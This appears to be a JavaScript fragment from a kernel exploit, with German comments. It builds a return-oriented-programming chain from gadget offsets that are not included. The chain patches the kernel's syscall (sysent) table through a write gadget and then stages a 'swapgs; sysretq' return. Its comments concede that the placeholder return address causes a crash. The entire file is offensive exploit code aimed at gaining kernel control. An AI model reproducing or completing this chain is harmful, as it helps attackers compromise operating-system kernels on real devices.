window.KerRop = {
    buildChain: function() {
        // Wir brauchen mehr Platz für die Return-Vorbereitung
        let chain = new ArrayBuffer(80); 
        let view = new DataView(chain);
        let offset = 0;
        const push = (val) => { view.setBigUint64(offset, BigInt(val), true); offset += 8; };

        // 1. Wert laden (swapgs; sysretq Adresse)
        push(KerOffsets.POP_RAX_RET);
        push(KerOffsets.SWAPGS_SYSRETQ);
        
        // 2. Ziel-Adresse laden (Sysent Table)
        push(KerOffsets.POP_RBX_RET);
        push(KerOffsets.TARGET_WRITE);
        
        // 3. Write ausführen: Sysent Table patchen
        push(KerOffsets.MOV_RBX_RAX_RET);

        // 4. Exit-Vorbereitung (Userland Context wiederherstellen)
        // Wir setzen RCX (Return RIP) auf eine Dummy-Adresse, da wir hoffen, dass die JS-Engine nicht sofort crasht
        push(KerOffsets.POP_RCX_RET);
        push(0x4141414141414141); // Dummy RIP (wird zum Crash führen, aber sauberer)

        // 5. R11 (RFLAGS) setzen
        push(KerOffsets.POP_R11_RET);
        push(0x202); // Standard RFLAGS

        // 6. Der eigentliche Exit (wird durch Sysretq ausgelöst, nachdem wir zum Sysent Handler gesprungen sind)
        // Hinweis: Da wir den Sysent Handler gepatcht haben, rufen wir ihn jetzt auf.
        // Dies ist nur der Fallback, falls der Trigger direkt zurückspringt.
        push(KerOffsets.SWAPGS_SYSRETQ);

        return new Uint8Array(chain);
    },
    // Schreibt das 0xDEADBEEF Muster in ein Array
    applyMarker: function(buffer) {
        let view = new DataView(buffer);
        // Schreibe Marker an den Anfang
        view.setBigUint64(0, 0xDEADBEEFDEADBEEFn, true);
        return buffer;
    }
};
